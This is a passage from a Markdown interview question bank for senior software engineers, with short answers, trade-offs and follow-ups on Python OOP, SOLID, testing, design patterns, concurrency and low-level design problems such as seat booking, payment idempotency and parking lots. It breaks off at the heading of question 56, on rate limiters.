# Question Bank (182 SDE-III Questions)

Cover the answer, say yours out loud, then compare. A strong SDE-III answer names the **trade-off**, not only the label. Every question links to its full topic page for deeper study. The longest answers start with **Say this first**: one or two sentences to open with. Give the details when the interviewer asks.

---

## 1. OOP, SOLID, Testing & Clean Code (1–18)

**1. `Protocol` or `ABC` in Python?**
`Protocol` uses structural typing: any class implementing the required methods fits without inheriting from a shared base, which decouples packages cleanly. `ABC` enforces explicit inheritance (or `.register()`) and blocks instantiating incomplete subclasses at runtime. Trade-off: `Protocol` keeps coupling low; `ABC` gives runtime enforcement and shared base helper methods.
*Follow-up:* Does `Protocol` check types at runtime? Not by default—only static type checkers do; `@runtime_checkable` enables `isinstance()`, which still checks only attribute presence, not parameter or return types.
Topic: [OOP Foundations](../lld/00_oop_foundations/README.md)

**2. Composition or inheritance?**
Prefer composition when behaviours vary independently or may swap at runtime; inherit only for a strict "is-a" subtype that honours every contract of its parent. Trade-off: composition adds small forwarding wrappers, while deep inheritance hierarchies create fragile base-class coupling.
*Follow-up:* When is shallow inheritance still reasonable? For a small sealed hierarchy sharing an invariant template or domain error base class (e.g., `PaymentError` subclasses).
Topic: [OOP Foundations](../lld/00_oop_foundations/README.md)

**3. Why is a mutable default argument (`def add(x, items=[])`) a bug in Python?**
Default argument objects are evaluated once when `def` runs, not per call, so every call that omits the parameter mutates the same shared list. Use `None` and initialize inside the function, or `field(default_factory=list)` in dataclasses. Trade-off: tiny boilerplate line in exchange for isolating callers from hidden cross-call corruption.
*Follow-up:* Does a tuple default like `items=()` have this bug? No, because tuples are immutable, so no call can mutate it in place.
Topic: [OOP Foundations](../lld/00_oop_foundations/README.md)

**4. What does `@dataclass(frozen=True)` give you—and what does it *not* protect?**
Reassigning any field raises `FrozenInstanceError`, and with default `eq=True` Python generates `__hash__` from all compared fields. Trade-off: freezing is shallow, so a `list` or `dict` field can still be mutated in place and makes `hash()` raise `TypeError`.
*Follow-up:* How do you make a frozen dataclass deeply immutable and hashable? Store `tuple` or `frozenset` instead of `list`/`set`, and copy mutable inputs defensively in `__post_init__`.
Topic: [OOP Foundations](../lld/00_oop_foundations/README.md)

**5. Why should a value object like `Money` reject `float` and `bool`?**
Binary floating point cannot represent base-10 fractions like `0.1 + 0.2` exactly, causing penny drift in ledgers, and in Python `bool` subclasses `int` (`True == 1`). Store integer minor units (`int`, checking `not isinstance(v, bool)`) or `Decimal`. Trade-off: explicit minor-unit math requires currency-aware rounding rules, but eliminates silent accounting drift.
*Follow-up:* How do you split \$10.00 (1,000 cents) evenly across 3 people? Give `1000 // 3 = 333` cents each and assign the `1000 % 3 = 1` remainder cent deterministically (e.g., to the payer or first sorted participant) so the sum stays exact.
Topic: [OOP Foundations](../lld/00_oop_foundations/README.md)

**6. How does `__slots__` help on high-count domain objects, and what is the catch?**
`__slots__` replaces each instance's per-object `__dict__` with fixed C-level descriptors, cutting per-instance memory significantly when holding millions of objects. Trade-off: you cannot attach arbitrary dynamic attributes at runtime, and multiple inheritance with non-empty `__slots__` raises `TypeError`.
*Follow-up:* Can dataclasses use slots cleanly? Yes—`@dataclass(slots=True)` generates `__slots__` automatically in Python 3.10+.
Topic: [OOP Foundations](../lld/00_oop_foundations/README.md)

**7. What does Single Responsibility Principle (SRP) actually mean?**
A module or class should have one *reason to change* (one cohesive stakeholder or domain responsibility)—not "one tiny method per class". Trade-off: splitting too aggressively scatters logic across dozens of trivial files; keeping unrelated concerns together causes billing edits to break notifications.
*Follow-up:* How do you spot an SRP violation during code review? When a single class imports unrelated infrastructure (SQL, SMTP, PDF rendering) and every unrelated ticket modifies the same file.
Topic: [Single Responsibility](../lld/01_solid_principles/01_single_responsibility/README.md)

**8. How do you apply Open-Closed Principle (OCP) without over-engineering?**
Keep core orchestration closed to edits when new variants arrive by injecting small abstractions (like `PricingStrategy` or `NotificationChannel`). Trade-off: creating plugin hierarchies for a single fixed requirement adds indirection for zero value—apply OCP where real variation exists or is imminent.
*Follow-up:* What breaks OCP in a typical checkout service? A growing `if/elif` chain on payment provider or discount type scattered across five methods.
Topic: [Open-Closed](../lld/01_solid_principles/02_open_closed/README.md)

**9. Explain Liskov Substitution Principle (LSP) with a concrete violation.**
Any caller holding a base type must keep working correctly when handed any subtype—meaning subtypes cannot strengthen preconditions, weaken postconditions, or break invariants. A `ReadOnlyList` subclassing `list` and raising `NotImplementedError` on `append()` violates LSP. Trade-off: enforcing LSP sometimes requires splitting an inheritance tree into separate protocols.
*Follow-up:* How do you fix `ReadOnlyList`? Depend on `Sequence` (read-only) for readers and `MutableSequence` only for writers.
Topic: [Liskov Substitution](../lld/01_solid_principles/03_liskov_substitution/README.md)

**10. Why does Interface Segregation Principle (ISP) matter in microservices and LLD?**
Fat interfaces force implementers to stub unused methods and force callers to recompile or break when unrelated methods change. Split into narrow role-focused protocols (e.g., `OrderReader` vs. `OrderWriter`). Trade-off: more small interfaces to name, in exchange for cleaner mocks and looser coupling.
*Follow-up:* How does ISP help unit testing? A test for a read-only report only needs a 1-method stub instead of faking a 15-method repository.
Topic: [Interface Segregation](../lld/01_solid_principles/04_interface_segregation/README.md)

**11. What is Dependency Inversion Principle (DIP) vs. Dependency Injection (DI)?**
DIP is the design rule: high-level business logic should depend on abstractions (`PaymentGateway` protocol), not concrete adapters (`StripeClient`). DI is the wiring technique: passing concrete implementations in through the constructor. Trade-off: constructor injection adds a composition root at startup, but makes business logic trivial to test offline.
*Follow-up:* Why is creating `StripeClient()` inside `CheckoutService.pay()` harmful? Every unit test hits the network or requires fragile monkey-patching of module internals.
Topic: [Dependency Inversion](../lld/01_solid_principles/05_dependency_inversion/README.md)

**12. Stub, fake, or mock in unit tests—which do you pick for a payment gateway?**
Use a **fake** (a tiny working in-memory stand-in that can succeed, decline, or time out and records charged IDs) rather than a strict call-order mock. Trade-off: fakes take a few extra lines to write, but they test real behaviour and survive refactors that break brittle mock expectations.
*Follow-up:* What is the one thing a fake alone cannot prove? That your code matches the real third-party API's exact wire format and error codes—cover that with a thin contract or integration test.
Topic: [Unit Testing](../lld/05_testing/01_unit_testing/README.md)

**13. How do you test time-dependent expiry logic without `time.sleep()`?**
Inject a `clock: Callable[[], float]` (defaulting to `time.monotonic`) into the service constructor; in tests, advance a fake clock list (`now[0] += 61.0`). Trade-off: one extra constructor parameter, eliminating slow and flaky CI tests.
*Follow-up:* Why default to `time.monotonic` rather than `time.time` for TTLs? System wall clocks can jump backward on NTP adjustments, whereas `time.monotonic` never goes backward.
Topic: [Unit Testing](../lld/05_testing/01_unit_testing/README.md)

**14. Why is 95% line coverage not proof that your tests catch bugs?**
Coverage only proves lines *executed*, not that assertions verified the right state changes or edge races. Mutate a guard (e.g., delete an idempotency check) and see whether a test fails. Trade-off: chasing 100% coverage wastes effort on trivial getters instead of high-risk invariants.
*Follow-up:* With 10 minutes left in an interview, which 5 tests give the highest signal? Happy path, exact boundary (`stock == qty` vs `qty + 1`), duplicate idempotent request, failure/timeout recovery, and a multi-thread race on the last unit.
Topic: [Unit Testing](../lld/05_testing/01_unit_testing/README.md)

**15. How do you verify in a unit test that a lock is NOT held during a slow external call?**
Add a callback hook inside the fake gateway that signals `in_call.set()` and blocks on `release.wait(5)`; once `in_call` triggers, have a second thread call a read or unrelated write method with a short timeout (e.g., `1 s`). Trade-off: requires a tiny test hook on the fake, but deterministically proves lock-free I/O without fragile sleeps.
*Follow-up:* Why put `release.set()` inside a `finally:` block? So a failed assertion never leaves the background thread deadlocked until the test runner times out.
Topic: [Unit Testing](../lld/05_testing/01_unit_testing/README.md)

**16. When should you refactor a long `if/elif` chain into polymorphism vs. leaving it alone?**
Refactor when the same branching condition repeats in multiple places or new variants are added frequently; leave a simple 2–3 branch `if/elif` alone when the set of cases is small and fixed. Trade-off: polymorphism eases adding new types, while a single `match`/`if` keeps all branches readable in one place.
*Follow-up:* What is the safest way to refactor legacy code that lacks tests? Write characterization tests around the public inputs/outputs first, then make small behaviour-preserving steps one at a time.
Topic: [Clean Code & Refactoring](../lld/05_testing/02_clean_code_and_refactoring/README.md)

**17. Why prefer explicit domain exceptions over returning `None` or boolean `False` on business failures?**
Returning `False` forces callers to guess *why* an operation failed (out of stock vs. expired hold vs. payment timeout) and makes silent ignoring easy. Typed domain exceptions (`OutOfStockError`, `PaymentOutcomeUnknownError`) carry context and map cleanly to HTTP `409`/`402`/`202`. Trade-off: exceptions should represent exceptional/rejected paths, not normal hot-loop control flow.
*Follow-up:* Why group them under a common base like `HotelError(Exception)`? Callers can catch all expected business errors separately from unexpected programming bugs like `KeyError`.
Topic: [Clean Code & Refactoring](../lld/05_testing/02_clean_code_and_refactoring/README.md)

**18. Why shouldn't an equality check (`__eq__`) ignore a field that changes observable value?**
If two objects with different observable contents compare equal, sets, dicts, and deduplication caches treat distinct items as identical—causing silent data loss or wrong cache hits. Trade-off: computing equality over large content costs more CPU, so include either content identity or a hash/version key that uniquely identifies it.
*Follow-up:* What invariant must `__eq__` and `__hash__` always satisfy in Python? If `a == b`, then `hash(a) == hash(b)` must hold (the converse is not required).
Topic: [OOP Foundations](../lld/00_oop_foundations/README.md)

---

## 2. Design Patterns (19–36)

**19. Strategy vs. Template Method—how do you choose?**
Strategy uses **composition** to swap an entire algorithm at runtime (e.g., `WeekendPremiumPricing`); Template Method uses **inheritance** to fix an invariant skeleton while letting subclasses override individual hooks. Trade-off: Strategy is more flexible and testable; Template Method enforces step ordering when subclasses must not alter the overall sequence.
*Follow-up:* When can a Strategy in Python be just a plain function instead of a class? Whenever the strategy needs no internal state or configuration—a `Callable` avoids unnecessary class boilerplate.
Topic: [Strategy Pattern](../lld/02_design_patterns/01_strategy/README.md)

**20. Factory Method vs. Abstract Factory—what is the difference?**
Factory Method creates **one** product through an overridable method; Abstract Factory creates a **coordinated family** of related products (e.g., Stripe charge + refund + webhook parser) so mismatched parts cannot be mixed. Trade-off: Abstract Factory keeps families consistent, but adding a new product kind requires updating every factory implementation.
*Follow-up:* When is a simple dictionary registry (`PROVIDERS[name]`) better than a factory hierarchy? In Python, mapping keys to callables gives open registration without subclassing a factory per type.
Topic: [Factory Pattern](../lld/02_design_patterns/02_factory/README.md)

**21. What are the two biggest production bugs in the Observer pattern?**
(1) Notifying observers while holding a lock (causing deadlocks or stalling all callers on a slow listener), and (2) letting one throwing listener abort the main transaction or skip remaining listeners. Snapshot the listener list under lock, notify *outside* the lock, and isolate each listener's exceptions via an error hook. Trade-off: snapshots can notify a listener that unsubscribed a microsecond ago.
*Follow-up:* How do you prevent memory leaks from forgotten observers? Provide explicit `unsubscribe()` handles or use weak references (`weakref`) for short-lived UI subscribers.
Topic: [Observer Pattern](../lld/02_design_patterns/03_observer/README.md)

**22. Decorator vs. Proxy—they look identical structurally, so how do they differ?**
Decorator **adds or stacks behaviours** (retry + logging + rate-limit wrapping a client) chosen by the caller; Proxy **controls access** to a target (lazy loading, auth checks, caching, remote RPC stub) while keeping the exact same semantic contract. Trade-off: deep decorator chains make stack traces and ordering rules (e.g., retry outside vs. inside timeout) tricky to reason about.
*Follow-up:* Should a retry decorator wrap a per-attempt timeout decorator, or vice versa? Retry should wrap the per-attempt timeout so each attempt gets a fresh timeout—with an overall deadline wrapping the entire retry loop.
Topic: [Decorator Pattern](../lld/02_design_patterns/04_decorator/README.md)

**23. When is the State pattern worth replacing `if state == ...` checks?**
When an entity has many states (*4+*) and each state changes behaviour across several operations (e.g., Vending Machine or Order lifecycle). Trade-off: State classes eliminate giant conditionals and make illegal transitions explicit, but add class sprawl for trivial 2-state flags.
*Follow-up:* How do you keep State objects lightweight across millions of orders? Make state objects stateless singletons (Flyweights) and pass the mutable context record into each method call.
Topic: [State Pattern](../lld/02_design_patterns/05_state/README.md)

**24. When does Chain of Responsibility shine, and what is its failure mode?**
It shines in request pipelines (auth → rate limit → validation → handler) where steps can short-circuit, transform, or reorder cleanly. Failure mode: a request falls off the end unhandled, or a cyclic link loops forever. Trade-off: flexible pipeline assembly at the cost of harder static tracing of which handler actually ran.
*Follow-up:* How is middleware in web frameworks related to Chain of Responsibility? It is a bidirectional Chain of Responsibility where each handler can run code both before and after calling `next(request)`.
Topic: [Chain of Responsibility](../lld/02_design_patterns/06_chain_of_responsibility/README.md)

**25. When should you use the Builder pattern in Python instead of keyword arguments?**
Python's keyword arguments and dataclasses handle simple optional parameters cleanly; use Builder only when construction needs multi-step validation, cross-field invariants, or reusable partial presets (e.g., complex SQL/HTTP query builders). Trade-off: Builder enforces valid immutable outputs, while adding an extra mutable helper class.
*Follow-up:* What bug happens if a Builder is reused across two `.build()` calls without copying? Both built objects can end up sharing the same internal lists or headers.
Topic: [Builder Pattern](../lld/02_design_patterns/07_builder/README.md)

**26. Adapter vs. Facade—how do you explain the difference in one sentence?**
Adapter converts an existing incompatible interface into the interface a caller expects; Facade hides a complex multi-class subsystem behind a simpler high-level entry point. Trade-off: a Facade simplifies common paths, but can turn into a bloated God Object if every edge case is piled onto it.
*Follow-up:* Can a caller bypass a Facade when needed? Yes—a good Facade simplifies the 80% path without preventing advanced callers from using underlying components directly.
Topic: [Adapter & Facade](../lld/02_design_patterns/08_adapter_facade/README.md)

**27. Why do senior interviewers often push back on the Singleton pattern?**
Global singletons create hidden state shared across tests, hide dependencies from constructors, and make concurrent testing or multi-tenant instances painful. Prefer creating one instance at the application's composition root and passing it via Dependency Injection. Trade-off: DI requires wiring parameters explicitly, but keeps every class isolated and testable.
*Follow-up:* If you *must* build a thread-safe lazy Singleton in Python, how do you avoid races? Guard initialization with a module-level `threading.Lock` (or rely on Python's import lock via module-level initialization).
Topic: [Singleton Pattern](../lld/02_design_patterns/09_singleton/README.md)

**28. How does the Command pattern enable undo/redo and atomic macros?**
Each edit becomes an object storing both `apply()` and exact `revert()` (plus cursor/context state); a `CompositeCommand` groups sub-commands so a macro or `replace_all` undoes as one step and rolls back partial edits on failure. Trade-off: every new edit type must implement an exact inverse, and history needs a bounded `maxlen` to cap memory.
*Follow-up:* What must happen to the redo stack when a new edit occurs after `undo()`? Clear it immediately, because branching history would make stale redo offsets corrupt the document.
Topic: [Command Pattern](../lld/02_design_patterns/10_command/README.md)

**29. What is the "Hollywood Principle" in Template Method, and its main pitfall?**
"Don't call us, we'll call you"—the base class controls the lifecycle algorithm (`validate → execute → audit`) and calls subclass hooks at fixed points. Pitfall: tight coupling to the base class means changing a hook signature or step order can silently break subclasses. Trade-off: guaranteed invariant ordering vs. reduced subclass freedom.
*Follow-up:* How do you stop subclasses from accidentally overriding the template method itself? Document it clearly, mark it `@typing.final`, and keep hooks small and well-specified.
Topic: [Template Method](../lld/02_design_patterns/11_template_method/README.md)

**30. Name three real-world types of Proxy and one subtle risk of caching proxies.**
Virtual proxy (lazy-loads heavy objects), Protection proxy (enforces RBAC before forwarding), and Caching proxy (memoizes expensive reads). Subtle risk: serving cached data across users without scoping the cache key by caller identity/permissions leaks private records. Trade-off: lower latency vs. staleness and authorization bugs.
*Follow-up:* How do you prevent a caching proxy from hammering the origin when a hot key expires? Combine the proxy with single-flight coalescing so only one caller refreshes while concurrent callers wait.
Topic: [Proxy Pattern](../lld/02_design_patterns/12_proxy/README.md)

**31. How does the Composite pattern handle tree cycles and deep nesting safely?**
Composite lets callers treat leaves (`FileNode`) and containers (`DirectoryNode`) uniformly through one protocol. Guard against cycles by rejecting adding an ancestor into its own descendant under a tree lock, and traverse iteratively with an explicit stack so trees > 1,000 levels never hit Python's recursion limit. Trade-off: uniform interface makes leaf-only or container-only operations slightly less type-specific.
*Follow-up:* Should `add_child()` live on the base `Node` protocol or only on `DirectoryNode`? Only on `DirectoryNode` (type-safe ISP), so callers cannot accidentally try adding children to a file leaf.
Topic: [Composite Pattern](../lld/02_design_patterns/13_composite/README.md)

**32. Why return a lazy Iterator / generator instead of a full `list` for paginated queries?**
A lazy iterator fetches pages on demand in $O(\text{page\_size})$ memory instead of buffering millions of rows into RAM at once. Trade-off: iterators are single-pass and can see concurrent mutations mid-scan unless backed by a snapshot or keyset cursor.
*Follow-up:* What happens if you add or remove keys of a Python `dict` or `set` while iterating over it? It normally raises `RuntimeError` ("changed size during iteration"). Loop over a copy such as `list(d)`. Replacing the value of an existing key is allowed.
Topic: [Iterator Pattern](../lld/02_design_patterns/14_iterator/README.md)

**33. When does Mediator reduce complexity, and when does it backfire?**
Mediator turns an $O(N^2)$ mesh of direct component-to-component references (e.g., chat rooms, UI form widgets, ATC) into $O(N)$ links through one coordinator. It backfires if every component's business logic migrates into the mediator, creating a monolithic God Object. Trade-off: decoupled peers vs. a central hub that must stay thin.
*Follow-up:* Mediator vs. Observer? Observer broadcasts events to unknown subscribers; Mediator actively coordinates rules and routing among a known set of collaborating peers.
Topic: [Mediator Pattern](../lld/02_design_patterns/15_mediator/README.md)

**34. Why pair Repository with Unit of Work instead of committing inside every repository method?**
If `OrderRepo.save()` and `InventoryRepo.decrement()` each commit separately, a crash between them leaves an order with unreserved stock. Unit of Work shares one transaction/session across multiple repositories and commits or rolls back atomically. Trade-off: extra session lifecycle plumbing in exchange for cross-aggregate atomicity and clean test fakes.
*Follow-up:* What should a Repository interface *never* leak to business logic? Database-specific cursors, ORM lazy-loading traps, or raw SQL query objects.
Topic: [Repository & Unit of Work](../lld/02_design_patterns/16_repository_unit_of_work/README.md)

**35. Flyweight vs. Prototype—how do they work together in a map or game engine?**
Flyweight shares immutable heavy state (e.g., one `Icon` bitmap per kind across 100,000 map pins) to slash memory; Prototype clones a pre-configured template while deciding per field what to deep-copy (own `tags` list) vs. share (immutable `icon`). Trade-off: mutating a shared flyweight corrupts every instance, and shallow-copying a prototype leaks inner lists.
*Follow-up:* How do you prevent a Flyweight cache from growing unboundedly when keys are user-supplied? Cap the key set, use LRU eviction, or store values in a `weakref.WeakValueDictionary`.
Topic: [Five More Patterns](../lld/02_design_patterns/17_five_more_patterns/README.md)

**36. Bridge vs. Visitor vs. Memento—when does each one fit?**
Use **Bridge** when two dimensions vary independently (reports × output formats: $5 + 4 = 9$ classes instead of $5 \times 4 = 20$); **Visitor** when element classes are fixed but new operations are added often (double dispatch via `accept()`); **Memento** to capture/restore opaque state snapshots without exposing internals. Trade-off: Visitor breaks every visitor when a new element type is added, and Memento copies full state per save (use Command when state is huge and edits are small).
*Follow-up:* Why must Memento copy mutable state on *both* `save()` and `restore()`? Copying on `save()` isolates the snapshot from later edits; copying again on `restore()` lets the same snapshot be restored multiple times safely.
Topic: [Five More Patterns](../lld/02_design_patterns/17_five_more_patterns/README.md)

---

## 3. Concurrency (37–50)

**37. Does Python's GIL make `count += 1` thread-safe?**
No. `count += 1` executes load, add, and store as separate bytecode steps, so another thread can interleave and lose an update. Use a lock. Moreover, Python 3.14+ officially supports an optional free-threaded (no-GIL) build, so never rely on the GIL for correctness. Trade-off: locking adds small overhead per critical section, guaranteeing exact counts.
*Follow-up:* Are compound check-then-act calls on `dict` (`if k not in d: d[k] = v`) thread-safe? No—two threads can both see `k not in d` and overwrite each other's value unless guarded by one lock.
Topic: [Locks & Deadlocks](../lld/03_concurrency/01_locks_and_deadlocks/README.md)

**38. Threads, `multiprocessing`, or `asyncio` in Python?**
Use `asyncio` for tens of thousands of concurrent network I/O tasks with low memory per task; threads for modest I/O concurrency or blocking C/SDK libraries; `multiprocessing` for CPU-bound Python work on the default GIL build (or threads on the free-threaded build). Trade-off: `multiprocessing` isolates memory and pays serialization/IPC cost; `asyncio` requires non-blocking libraries everywhere.
*Follow-up:* What happens if one `async def` handler calls `time.sleep(2)` or a synchronous DB driver? It blocks the entire event loop, freezing every other coroutine on that worker for 2 seconds—offload blocking calls with `asyncio.to_thread()`.
Topic: [Asyncio vs. Threads](../lld/03_concurrency/05_asyncio_vs_threads/README.md)

**39. What are the four Coffman conditions for deadlock, and the simplest way to prevent it in code?**
Mutual exclusion, hold-and-wait, no preemption, and circular wait. Breaking **circular wait** via a strict global lock order (e.g., always lock `min(acct_a, acct_b)` before `max(acct_a, acct_b)`) prevents deadlocks cleanly with zero retry loops. Trade-off: requires knowing all needed locks upfront or sorting keys before acquiring.
*Follow-up:* Why is holding a lock while invoking a caller-supplied callback or network call a deadlock hazard? The callback may re-enter the service on another thread or take a second lock in the opposite order, and a slow network call stalls every waiter.
Topic: [Locks & Deadlocks](../lld/03_concurrency/01_locks_and_deadlocks/README.md)

**40. Why must you always wait on a `threading.Condition` inside a `while` loop (or `wait_for`)?**
When a thread wakes from `cond.wait()`, another consumer may have already grabbed the item before it re-acquired the lock, or the OS may trigger a spurious wakeup. Using `while not predicate(): cond.wait()` (or `cond.wait_for(predicate, timeout=...)`) re-verifies the invariant safely. Trade-off: negligible extra check, preventing subtle race bugs under load.
*Follow-up:* When do you need `notify_all()` instead of `notify()`? Whenever waiting threads are checking *different* predicates (e.g., readers vs. writers, or heterogeneous resource sizes) so waking only one wrong waiter could hang the rest.
Topic: [Producer-Consumer](../lld/03_concurrency/02_producer_consumer/README.md)

**41. How does a bounded Producer-Consumer queue implement backpressure and clean shutdown?**
A bounded queue blocks or rejects producers (`Full`) once capacity is reached, preventing OOM under bursts. For shutdown, stop accepting new items, enqueue one sentinel ("poison pill") per consumer worker (or set a closed flag + `notify_all()`), and drain remaining items before joining threads. Trade-off: blocking producers slows upstream callers, whereas dropping/rejecting sheds load to protect latency.
*Follow-up:* Why not use `daemon=True` threads to "solve" shutdown? Daemon threads are killed abruptly at interpreter exit, corrupting mid-flight writes and losing queued work.
Topic: [Producer-Consumer](../lld/03_concurrency/02_producer_consumer/README.md)

**42. How do you size a thread pool and handle overload?**
For CPU-bound tasks, cap workers near physical CPU cores (extra threads only add context-switching overhead); for I/O-bound tasks, size by expected concurrency × wait ratio (`cores × (1 + wait/compute)`), bounded by downstream DB connection limits. Always use a **bounded work queue** and an explicit rejection policy (fail fast with `429`/`503` or caller-runs). Trade-off: unbounded queues hide overload until memory blows up and every request times out anyway.
*Follow-up:* Why shouldn't two dependent stages (parent tasks that block waiting on child tasks) share the same fixed-size thread pool? If all threads fill with parent tasks waiting for child tasks queued behind them, the pool deadlocks permanently.
Topic: [Thread Pool](../lld/03_concurrency/03_thread_pool/README.md)

**43. What is writer starvation in a Read-Write Lock, and how do you fix it?**
In a reader-preferring RWLock, a continuous stream of overlapping readers keeps `active_readers > 0` forever so a waiting writer never acquires the lock. Fix with **writer preference** (block new readers whenever `waiting_writers > 0`) or a fair FIFO queue. Trade-off: writer preference lowers read throughput during bursts of writes, and RWLocks cost more overhead than a plain mutex when critical sections are tiny.
*Follow-up:* When is a plain `threading.Lock` faster than an RWLock? When critical sections are very short (microseconds of dict access) or writes are frequent. Measure both.
Topic: [Read-Write Lock](../lld/03_concurrency/04_read_write_lock/README.md)

**44. Two threads miss the same cache key at once. How does single-flight prevent a stampede?**
The first thread inserts an in-flight `Future`/`Event` placeholder under the lock, releases the lock, and loads from the DB; concurrent callers for the same key wait on that shared placeholder (with a timeout!) instead of hitting the DB. Trade-off: waiters share the leader's latency (and if the leader fails, waiters must either receive the error or elect one new leader, never stay stuck).
*Follow-up:* What happens if the leader thread throws an exception and forgets to remove/complete the in-flight entry? Every subsequent request for that key hangs or fails forever—always settle and evict the placeholder in a `finally:` block.
Topic: [Caching & Thundering Herd](../hld/01_fundamentals/03_caching_and_thundering_herd/README.md)

**45. What trap comes with `threading.RLock` when notifying listeners?**
`RLock` lets the same thread acquire the lock recursively (e.g., `replace_all()` calling `insert_text()`), but leaving an inner `with self._lock:` only decrements the recursion count—it does **not** release the lock if an outer method still holds it! Calling a listener inside the inner method runs user code while the lock is still held. Trade-off: collect notifications and flush them only after exiting the outermost lock scope.
*Follow-up:* When is a plain `Lock` better than `RLock`? Almost always—a plain `Lock` fails fast on accidental re-entry, exposing broken layering immediately.
Topic: [Text Editor & Undo](../lld/04_machine_coding/30_text_editor_undo/README.md)

**46. How does a Semaphore differ from a Lock, and when do you use it?**
A Lock lets one thread in at a time; a Semaphore lets *N* in, ideal for capping concurrent DB connections or outbound RPC concurrency. Python trap: a plain `threading.Lock` has **no owner**, so any thread can release it. Only `RLock` checks the owner. Trade-off: releasing a semaphore one extra time silently inflates capacity—use `BoundedSemaphore` to catch it.
*Follow-up:* How do you prevent a leaking permit when a caller times out or raises? Acquire inside a `with sem:` context manager so release is guaranteed on exit.
Topic: [Classic Concurrency Problems](../lld/03_concurrency/06_classic_problems/README.md)

**47. Why is check-under-lock-1, compute-outside-lock, write-under-lock-2 dangerous without re-validation?**
Between releasing lock 1 and acquiring lock 2, another thread may have taken the room, depleted the stock, or cancelled the order (a classic TOCTOU race). Always re-verify the precondition (or guard with a version/state like `PAYING`) after re-acquiring lock 2 before mutating state. Trade-off: optimistic re-validation may retry on high contention, while keeping slow I/O completely outside locks.
*Follow-up:* What happens in a retry loop if a caller-supplied strategy returns an invalid plan (e.g., stock that never existed)? Validate the plan against the snapshot *before* retrying, otherwise a broken strategy loops forever.
Topic: [Inventory Management](../lld/04_machine_coding/28_inventory_management/README.md)

**48. How do you test a multi-thread race deterministically without relying on lucky timing?**
Use `threading.Event` hooks inside fakes to pause Thread A exactly in the critical window while Thread B runs. That makes the order certain. A `threading.Barrier(N)` only makes threads start close together, which raises the chance of a clash but does not guarantee it. Trade-off: requires lightweight injectable hooks, but turns a 1-in-50 flaky bug into a 100%-reproducible test.
*Follow-up:* How do you verify your race test actually catches races? Remove the lock or the re-check for a moment and confirm that the test fails every time.
Topic: [Unit Testing](../lld/05_testing/01_unit_testing/README.md)

**49. In `asyncio`, what happens if you cancel a task while it is holding an `asyncio.Lock` or mid-transaction?**
`asyncio.CancelledError` (a `BaseException` since Python 3.8, *not* `Exception`) is raised at the `await` point. Any cleanup written with `except Exception:` is skipped! Use `try ... finally:` (or `async with`) so locks release and partial state rolls back on cancellation too. Trade-off: swallowing `CancelledError` breaks task cancellation—always re-raise after cleanup.
*Follow-up:* Why should `with editor.group():` also catch `BaseException` rather than `Exception`? So a `KeyboardInterrupt` or cancellation mid-group still reverts partial edits instead of leaving the group stack permanently corrupt.
Topic: [Asyncio vs. Threads](../lld/03_concurrency/05_asyncio_vs_threads/README.md)

**50. What is the difference between a `Barrier` and a `Latch` (`Event`), and where does each fit?**
An `Event` (one-shot latch) lets any number of waiters proceed once a single trigger calls `.set()`; a `Barrier(N)` blocks until *N* participants all arrive, then releases all *N* together (and can reset for multi-phase algorithms). Trade-off: always pass a timeout to `wait(timeout=...)` so one crashed worker does not stall the remaining `N - 1` threads forever.
*Follow-up:* What happens to a `threading.Barrier` if one waiting thread times out? The barrier enters the `broken` state and raises `BrokenBarrierError` in all waiting threads so they fail fast instead of hanging.
Topic: [Classic Concurrency Problems](../lld/03_concurrency/06_classic_problems/README.md)

---

## 4. Machine Coding / LLD Problems (51–72)

**51. How do you stop two users from booking the same seat or room concurrently?**
Check availability and mark the seat/room as `HELD` in one atomic locked step (or in SQL: lock rows in sorted ID order + conditional `UPDATE ... RETURNING`). Transition `HELD -> PAYING` under lock *before* calling the external payment gateway so expiry or a duplicate confirm cannot race mid-charge. Trade-off: holds briefly reduce visible inventory, requiring a strict TTL with lazy expiry.
*Follow-up:* What if payment succeeds after the hold somehow lapsed? Guard against this by freezing expiry in `PAYING`; if a late settlement ever arrives after release, trigger an automatic refund and alert.
Topic: [BookMyShow](../lld/04_machine_coding/07_bookmyshow/README.md)

**52. A payment gateway call times out. Why must you NOT release the inventory immediately?**
A timeout means the outcome is **unknown**—the bank may have already debited the card. Freeing the seat or stock blindly risks double-selling before the settlement webhook arrives. Move the record to `PAYMENT_UNKNOWN` (keeping resources reserved), and resolve it via `reconcile()` using the same idempotency key. Trade-off: inventory stays held slightly longer until reconciliation completes.
*Follow-up:* Does a PSP returning "charge not found" 2 seconds after a timeout prove it wasn't paid? Not necessarily if the request is still in flight—retry lookup until the PSP confirms decline/cancellation or the idempotency window expires.
Topic: [Hotel Booking](../lld/04_machine_coding/26_hotel_booking/README.md)

**53. A caller sends the same `idempotency_key` with a different request payload. What should happen?**
Reject it with a conflict error (`409` / `IdempotencyConflictError`). Returning the old result silently would hide that the new parameters never executed. Store a deterministic fingerprint of the request alongside the result. Trade-off: requires deciding which fields belong in the fingerprint and when failed/expired keys may be freed.
*Follow-up:* Should a definitively declined payment free the idempotency key? Yes if you want callers to retry cleanly with the same key, or require a new key per attempt—be explicit and consistent across the API.
Topic: [Digital Wallet](../lld/04_machine_coding/22_digital_wallet/README.md)

**54. How do you design a Parking Lot that supports multiple floors, vehicle sizes, and pluggable pricing?**
Separate `ParkingSpot` (type, floor, occupancy) from `Ticket` (entry time, spot ID, status) and inject a `SpotAssignmentStrategy` (nearest entrance vs. balanced floors) plus `PricingStrategy` (hourly, flat, weekend). Guard spot claiming and release under lock while computing fees outside the lock. Trade-off: maintaining per-type free heaps gives $O(\log S)$ assignment vs. $O(S)$ scans.
*Follow-up:* What if a user scans their exit ticket twice at the gate? Make exit payment idempotent by `ticket_id` so the second scan returns the settled receipt without charging again.
Topic: [Parking Lot](../lld/04_machine_coding/01_parking_lot/README.md)

**55. In Splitwise, what is the trade-off between pairwise balances and debt simplification?**
Tracking exact pairwise edges preserves who actually owes whom, while debt simplification computes each user's net balance (`creditors` vs. `debtors`) and settles greedily to reduce transfers to at most `N - 1` transactions. Trade-off: minimizing the *exact* minimum number of transfers is NP-hard (subset-sum), so greedy matching of largest creditor and debtor is the practical $O(N \log N)$ choice.
*Follow-up:* How do you prevent rounding errors in unequal percentage splits? Work in integer minor units, validate percentages sum to 100%, and distribute remainder cents deterministically so total splits always equal the exact expense.
Topic: [Splitwise](../lld/04_machine_coding/02_splitwise/README.md)

**56. Token Bucket vs. Sliding Window Log vs. Fixed Window Counter in a Rate Limiter?**
